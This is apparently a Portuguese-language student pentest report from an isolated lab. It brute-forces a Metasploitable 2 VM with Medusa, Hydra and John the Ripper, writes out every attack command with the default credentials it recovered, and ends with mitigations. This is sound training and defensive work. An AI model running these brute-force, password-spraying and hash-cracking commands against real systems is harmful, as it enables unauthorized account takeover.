# Relatório de Pentest — Laboratório de Força Bruta com Medusa

> Relatório de laboratório educacional (DIO — Cibersegurança do Zero à Prática).
> Ambiente isolado, próprio, rede host-only sem internet. Resultados obtidos em
> execução real das VMs em 2026-12-05. Logs brutos em `report/evidence/`.

## 1. Escopo
- **Tipo:** estudo autorizado em laboratório (força bruta / password spraying).
- **Atacante:** Kali Linux 2026.3 — `192.168.56.102`.
- **Alvo:** Metasploitable 2 — `192.168.56.101`.
- **Rede:** VirtualBox host-only (`192.168.56.0/24`), sem acesso à internet.
- **Data:** 2026-12-05.
- **Autorização:** laboratório de propriedade do próprio estudante.

## 2. Metodologia
Reconhecimento (nmap) → geração de wordlists → força bruta por serviço (Medusa)
→ cadeia SMB (enum4linux + spraying) → validação (smbclient) → mitigações.

## 3. Reconhecimento
`nmap -sV --open` em `192.168.56.101` (evidência: `evidence/recon_services.txt`):

| Porta | Serviço | Versão |
|-------|---------|--------|
| 21 | ftp | vsftpd 2.3.4 |
| 22 | ssh | OpenSSH 4.7p1 Debian |
| 23 | telnet | Linux telnetd |
| 25 | smtp | Postfix |
| 53 | domain | ISC BIND 9.4.2 |
| 80 | http | Apache 2.2.8 (DAV/2) |
| 139/445 | netbios-ssn | Samba 3.0.20-Debian |
| 2049 | nfs | RPC 100003 |
| 2121 | ftp | ProFTPD 1.3.1 |
| 3306 | mysql | MySQL 5.0.51a |
| 5432 | postgresql | 8.3.x |
| 5900 | vnc | protocolo 3.3 |
| 8009 | ajp13 | Apache Jserv |

## 4. Achados por serviço

### 4.1 SSH (Medusa) — comprometido
- Comando: `medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M ssh -t 4 -F`
- Resultado: `ACCOUNT FOUND: [ssh] User: msfadmin Password: msfadmin [SUCCESS]`
- Severidade: **Crítica** — acesso administrativo remoto com senha trivial.
- Evidência: `evidence/loot_ssh.log`

### 4.2 FTP (Medusa) — comprometido
- Comando: `medusa -h 192.168.56.101 ... -M ftp -t 4 -F`
- Resultado: `ACCOUNT FOUND: [ftp] User: msfadmin Password: msfadmin [SUCCESS]`
- Severidade: **Alta** — credenciais e dados em texto claro.
- Evidência: `evidence/loot_ftp.log`

### 4.3 Telnet — serviço inseguro (cleartext)
- A porta 23 está aberta com `telnetd` (protocolo em texto claro).
- Brute force com Medusa e Hydra não negociou o prompt de login deste `telnetd`
  dentro do tempo definido, mesmo com a credencial válida — limitação de
  manuseio de banner/prompt das ferramentas, não robustez da senha.
- Independentemente disso, Telnet trafega credenciais em claro e deve ser
  **desativado** em favor de SSH. Evidência: `evidence/loot_telnet_hydra.log`.

### 4.4 Login web — DVWA (Hydra http-post-form) — comprometido
- Comando: `hydra -l admin -P passwords.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" -f`
- Resultado: `[80][http-post-form] login: admin password: password`.
- Severidade: **Alta** — formulário sem rate limiting, lockout ou CAPTCHA.
- Evidência: `evidence/loot_web_dvwa.log`.

### 4.5 Quebra offline de hash — John the Ripper
- Técnica demonstrada sobre um par passwd/shadow de laboratório com senha fraca
  (MD5-crypt, usuário `labuser`).
- Comando: `unshadow passwd shadow > combined && john --wordlist=passwords.txt combined`.
- Resultado: senha `batman` quebrada (`john --show` → `labuser:batman`).
- Observação: ilustra o ataque offline quando o atacante já possui os hashes;
  obter o `/etc/shadow` real exigiria acesso root no alvo.
- Evidência: `evidence/loot_john_show.txt`.

### 4.6 Cadeia SMB (enumeração + spraying) — comprometido
- Login anônimo permitido; shares expostos: `print$`, `tmp` ("oh noes!"), `opt`,
  `IPC$`, `ADMIN$` (Samba 3.0.20-Debian). Evidência: `evidence/loot_smb_shares.txt`.
- enum4linux enumerou usuários locais via RID (root, user, postgres, www-data,
  proftpd, sshd, ...). Evidência: `evidence/loot_smb_users.txt`.
- Spraying: `medusa -h 192.168.56.101 -U users.txt -p msfadmin -M smbnt` →
  `ACCOUNT FOUND: [smbnt] User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`.
  Evidência: `evidence/loot_smb_spray.log`.
- Validação: `smbclient -L //192.168.56.101 -U msfadmin%msfadmin` lista o share
  `msfadmin` (Home Directories). Evidência: `evidence/loot_smb_validate.txt`.
- Severidade: **Alta**.

## 5. Resumo de risco
| Achado | Serviço | Severidade | Probabilidade |
|--------|---------|------------|---------------|
| Senha padrão administrativa (msfadmin) | SSH | Crítica | Alta |
| Credenciais em texto claro | FTP | Alta | Alta |
| Login web sem anti-brute-force (admin:password) | HTTP/DVWA | Alta | Alta |
| Serviço Telnet em texto claro | Telnet | Média | Média |
| Login SMB anônimo + share exposto | SMB | Alta | Alta |
| Conta SMB fraca com acesso a ADMIN$ | SMB | Alta | Média |

## 6. Recomendações de mitigação
- Trocar todas as senhas padrão; exigir senhas fortes e únicas; bloquear senhas
  comuns/vazadas.
- Rate limiting e bloqueio de conta após N tentativas; implantar **fail2ban**.
- **MFA** nos serviços expostos (SSH).
- Abolir protocolos em texto claro: substituir Telnet/FTP por SSH/SFTP.
- Desativar login SMB anônimo e compartilhamentos desnecessários; aplicar ACLs.
- Desativar serviços não usados; restringir exposição (VPN / segmentação).
- Monitorar e alertar sobre falhas de autenticação repetidas.

## 7. Limitações observadas do Medusa
- Módulo telnet, baseado em banner/prompt, não casou sem ajuste fino — para
  formulários/serviços complexos, Patator ou Burp são mais adequados.
- Não quebra hashes offline (usar John the Ripper).

## 8. Conclusão
O Metasploitable 2 demonstrou, de forma controlada, como senhas fracas/padrão e
serviços sem proteção anti-brute-force levam a comprometimento imediato: a mesma
credencial trivial (`msfadmin:msfadmin`) abriu SSH, FTP e SMB (com acesso a
ADMIN$), o login web do DVWA caiu com `admin:password`, e o John quebrou um hash
fraco em segundos. As mitigações da seção 6 — senhas fortes, MFA, fail2ban, fim de
protocolos em texto claro e desativação de acesso anônimo — eliminam a maior
parte da superfície de ataque explorada.
